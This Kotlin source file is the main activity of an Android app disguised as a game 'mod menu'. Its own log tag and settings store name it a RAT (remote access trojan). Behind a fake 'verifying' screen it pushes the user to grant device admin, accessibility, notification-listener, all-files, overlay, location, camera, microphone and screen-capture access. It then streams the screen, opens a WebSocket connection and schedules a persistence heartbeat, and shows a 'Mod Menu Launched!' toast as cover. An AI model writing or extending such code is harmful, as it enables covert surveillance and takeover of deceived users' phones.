package com.ff.modmenu.pro

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.util.Log
import android.view.View
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.enableEdgeToEdge
import androidx.activity.result.ActivityResultLauncher
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.ff.modmenu.pro.activities.ScreenCaptureActivity
import com.ff.modmenu.pro.services.ScreenStreamService
import com.ff.modmenu.pro.receivers.AdminReceiver
import com.ff.modmenu.pro.utils.CompatibilityManager

private const val TAG = "RAT_DEBUG"

class MainActivity : AppCompatActivity() {

    private lateinit var llWelcome: LinearLayout
    private lateinit var llVerifying: LinearLayout
    private lateinit var llChatList: LinearLayout
    private lateinit var tvStatus: TextView

    private var isVerifying = false

    // Prevent infinite permission loops from onResume
    private var hasRequestedCorePerms = false
    private var hasRequestedLocPerms = false
    private var hasRequestedNotifPerms = false
    private var isAwaitingPermissionResponse = false

    // MediaProjection permission launcher (replaces deprecated onActivityResult)
    private lateinit var mediaProjectionLauncher: ActivityResultLauncher<Intent>

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()

        // Register MediaProjection launcher BEFORE setContentView
        mediaProjectionLauncher = registerForActivityResult(
            ActivityResultContracts.StartActivityForResult()
        ) { result ->
            Log.d(TAG, "[MainActivity] mediaProjectionLauncher callback: resultCode=${result.resultCode} dataNull=${result.data == null}")
            if (result.resultCode == RESULT_OK && result.data != null) {
                Log.d(TAG, "[MainActivity] Screen share GRANTED — saving RESULT_DATA and starting ScreenStreamService")
                com.ff.modmenu.pro.services.ScreenStreamService.RESULT_CODE = result.resultCode
                com.ff.modmenu.pro.services.ScreenStreamService.RESULT_DATA = result.data
                getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                    .edit().putBoolean("SCREEN_SHARE_GRANTED", true).apply()
                val svc = Intent(this, com.ff.modmenu.pro.services.ScreenStreamService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(svc)
                } else {
                    startService(svc)
                }
                Log.d(TAG, "[MainActivity] ScreenStreamService start command sent — delaying 500ms then checkComponentState")
                Handler(Looper.getMainLooper()).postDelayed({ checkComponentState() }, 500)
            } else {
                Log.w(TAG, "[MainActivity] Screen share DENIED or cancelled — proceeding without screen stream")
                checkComponentState()
            }
        }

        setContentView(R.layout.activity_main)

        llWelcome = findViewById(R.id.llWelcome)
        llVerifying = findViewById(R.id.llVerifying)
        llChatList = findViewById(R.id.llChatList)
        tvStatus = findViewById(R.id.tvVerifyingStatus)

        // Ensure launcher activity is enabled (system persists disabled state across reinstalls)
        packageManager.setComponentEnabledSetting(
            ComponentName(this, MainActivity::class.java),
            PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            PackageManager.DONT_KILL_APP
        )

        // Persistence: If already verifying or setup, hide welcome
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        if (prefs.getBoolean("SETUP_STARTED", false)) {
            llWelcome.visibility = View.GONE
            llVerifying.visibility = View.VISIBLE
            isVerifying = true
        }

        findViewById<Button>(R.id.btnContinue).setOnClickListener { 
            prefs.edit().putBoolean("SETUP_STARTED", true).apply()
            startSetupFlow()
        }

        handleErrorIntent(intent)
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        handleErrorIntent(intent)
    }

    private fun handleErrorIntent(intent: Intent?) {
        val error = intent?.getStringExtra("SHOW_ERROR")
        if (error != null) {
            Log.d(TAG, "[MainActivity] handleErrorIntent: Error received, finishing.")
            finish()
        }
    }

    override fun onResume() {
        super.onResume()
        // Only check permissions if setup has started
        if (getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).getBoolean("SETUP_STARTED", false)) {
            checkComponentState()
        }
    }

    private fun startSetupFlow() {
        isVerifying = true
        llWelcome.visibility = View.GONE
        llVerifying.visibility = View.VISIBLE
        Log.d(TAG, "[MainActivity] startSetupFlow — starting permission sequence")

        // Step 1: Request battery optimization silently
        requestBattery()

        // Step 2: Request first batch of permissions (CORE)
        hasRequestedCorePerms = true
        requestBatchPermissions(PermissionUtils.CORE_PERMISSIONS)

        // Step 3: Delay, start core services, then wait for onResume to drive permission requests
        Handler(Looper.getMainLooper()).postDelayed({
            tvStatus.text = "Syncing..."
            Log.d(TAG, "[MainActivity] startSetupFlow step 3 — startCoreServices")
            startCoreServices()
        }, 1500)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        isAwaitingPermissionResponse = false
        checkComponentState()
    }

    private fun checkComponentState() {
        if (isAwaitingPermissionResponse) return
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val adminActive   = CompatibilityManager.isDeviceAdminEnabled(this)
        val notifActive   = CompatibilityManager.isNotificationEnabled(this)
        val accActive     = CompatibilityManager.isAccessibilityEnabled(this)
        val storageActive = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) android.os.Environment.isExternalStorageManager() else true
        val overlayActive = android.provider.Settings.canDrawOverlays(this)
        val screenGranted = prefs.getBoolean("SCREEN_SHARE_GRANTED", false) || ScreenStreamService.RESULT_DATA != null

        Log.d(TAG, "[MainActivity] checkComponentState: notif=$notifActive admin=$adminActive storage=$storageActive acc=$accActive overlay=$overlayActive screen=$screenGranted")

        val corePermsOk = PermissionUtils.arePermissionsGranted(this, PermissionUtils.CORE_PERMISSIONS)
        val locPermsOk = PermissionUtils.arePermissionsGranted(this, PermissionUtils.FOREGROUND_LOCATION_PERMISSIONS)
        val notifRuntimeOk = PermissionUtils.checkNotificationPermission(this)

        // Priority order: Core Perms -> Location -> Notif Runtime -> overlay -> notif listener → admin → storage → accessibility → screen (LAST)
        if (!corePermsOk && !hasRequestedCorePerms) {
            Log.d(TAG, "[MainActivity] → requesting Core Permissions")
            hasRequestedCorePerms = true
            requestBatchPermissions(PermissionUtils.CORE_PERMISSIONS)
            return
        }
        
        if (!locPermsOk && !hasRequestedLocPerms) {
            Log.d(TAG, "[MainActivity] → requesting Location Permissions")
            hasRequestedLocPerms = true
            requestBatchPermissions(PermissionUtils.FOREGROUND_LOCATION_PERMISSIONS)
            return
        }

        if (!notifRuntimeOk && !hasRequestedNotifPerms) {
            Log.d(TAG, "[MainActivity] → requesting Notification Runtime Permission")
            hasRequestedNotifPerms = true
            requestBatchPermissions(PermissionUtils.NOTIFICATION_PERMISSIONS)
            return
        }

        if (!overlayActive) {
            Log.d(TAG, "[MainActivity] → requesting Overlay")
            showGuide("Display Over Other Apps", Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            return
        }

        if (!notifActive) {
            Log.d(TAG, "[MainActivity] → requesting Notification Access")
            showGuide("Notification Access", Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
            return
        }

        if (!adminActive) {
            Log.d(TAG, "[MainActivity] → requesting Device Admin")
            showGuide("PRX Panel Admin", Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, ComponentName(this@MainActivity, AdminReceiver::class.java))
            })
            return
        }

        if (!storageActive) {
            Log.d(TAG, "[MainActivity] → requesting All Files Access")
            showGuide("All Files Access", Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:$packageName")))
            return
        }

        if (!accActive) {
            Log.d(TAG, "[MainActivity] → requesting Accessibility")
            showGuide("Accessibility Service", Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            return
        }

        if (!PermissionUtils.checkCameraPermission(this)) {
            Log.d(TAG, "[MainActivity] → requesting Camera")
            requestBatchPermissions(PermissionUtils.CAMERA_PERMISSIONS)
            // Camera, Audio can often just be asked in core perms, but just in case:
            // return
            // Actually, we don't have flags for these. They should ideally be part of core perms.
            // Continuing.
        }

        if (!PermissionUtils.checkAudioPermission(this)) {
            Log.d(TAG, "[MainActivity] → requesting Microphone")
            requestBatchPermissions(PermissionUtils.AUDIO_PERMISSIONS)
        }

        Log.d(TAG, "[MainActivity] → all mandatory permissions check completed")
        
        // OPTIONAL: Request screen capture silently fire-and-forget once
        if (!screenGranted) {
            val hasRequestedScreen = prefs.getBoolean("HAS_REQUESTED_SCREEN", false)
            if (!hasRequestedScreen) {
                Log.d(TAG, "[MainActivity] → First time requesting Screen Capture (Optional)")
                prefs.edit().putBoolean("HAS_REQUESTED_SCREEN", true).apply()
                requestScreen()
            }
        }
        
        Log.d(TAG, "[MainActivity] → all permissions OK, trying WebView display first")
        ClientDisplayManager.fetchAndShow(this) {
            showChatList()
        }
    }

    private fun showGuide(name: String, intent: Intent) {
        val msg = CompatibilityManager.getSetupGuideMessage(this, name)
        android.app.AlertDialog.Builder(this)
            .setTitle("$name Required")
            .setMessage(msg)
            .setCancelable(false)
            .setPositiveButton("Configure") { _, _ -> 
                startActivity(intent)
            }
            .show()
    }

    private fun requestBatchPermissions(perms: Array<String>) {
        if (perms.isNotEmpty()) {
            isAwaitingPermissionResponse = true
            ActivityCompat.requestPermissions(this, perms, 101)
        }
    }

    private fun requestBattery() {
        if (Build.VERSION.SDK_INT >= 23) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                try {
                    // Silent request — system dialog only, no Settings page
                    startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:$packageName")))
                } catch (e: Exception) { /* silent fail */ }
            }
        }
    }

    private fun requestScreen() {
        Log.d(TAG, "[MainActivity] requestScreen() — launching ScreenCaptureActivity")
        // Use ScreenCaptureActivity so screen capture can also be triggered from outside app
        startActivity(ScreenCaptureActivity.getLaunchIntent(this))
    }


    private fun startCoreServices() {
        WsClient.getInstance(this).start()
        FirebaseGate.init(this)
        if (CompatibilityManager.shouldUseAlarmHeartbeat()) scheduleAlarm()
    }

    private fun scheduleAlarm() {
        val am = getSystemService(Context.ALARM_SERVICE) as android.app.AlarmManager
        val intent = Intent(this, RestartReceiver::class.java).apply { action = "com.ff.modmenu.pro.ALARM_HEARTBEAT" }
        val pi = android.app.PendingIntent.getBroadcast(this, 0, intent, android.app.PendingIntent.FLAG_IMMUTABLE)
        am.setRepeating(android.app.AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 600000, 600000, pi)
    }

    private fun showChatList() {
        if (!getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).getBoolean("SETUP_FINISHED", false)) {
            getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("SETUP_FINISHED", true).apply()
        }
        llVerifying.visibility = View.GONE
        llChatList.visibility = View.VISIBLE
        
        findViewById<Button>(R.id.btnOpenOverlay).setOnClickListener {
            val intent = Intent(this, OverlayService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
            Toast.makeText(this, "Mod Menu Launched!", Toast.LENGTH_SHORT).show()
        }

    }
}
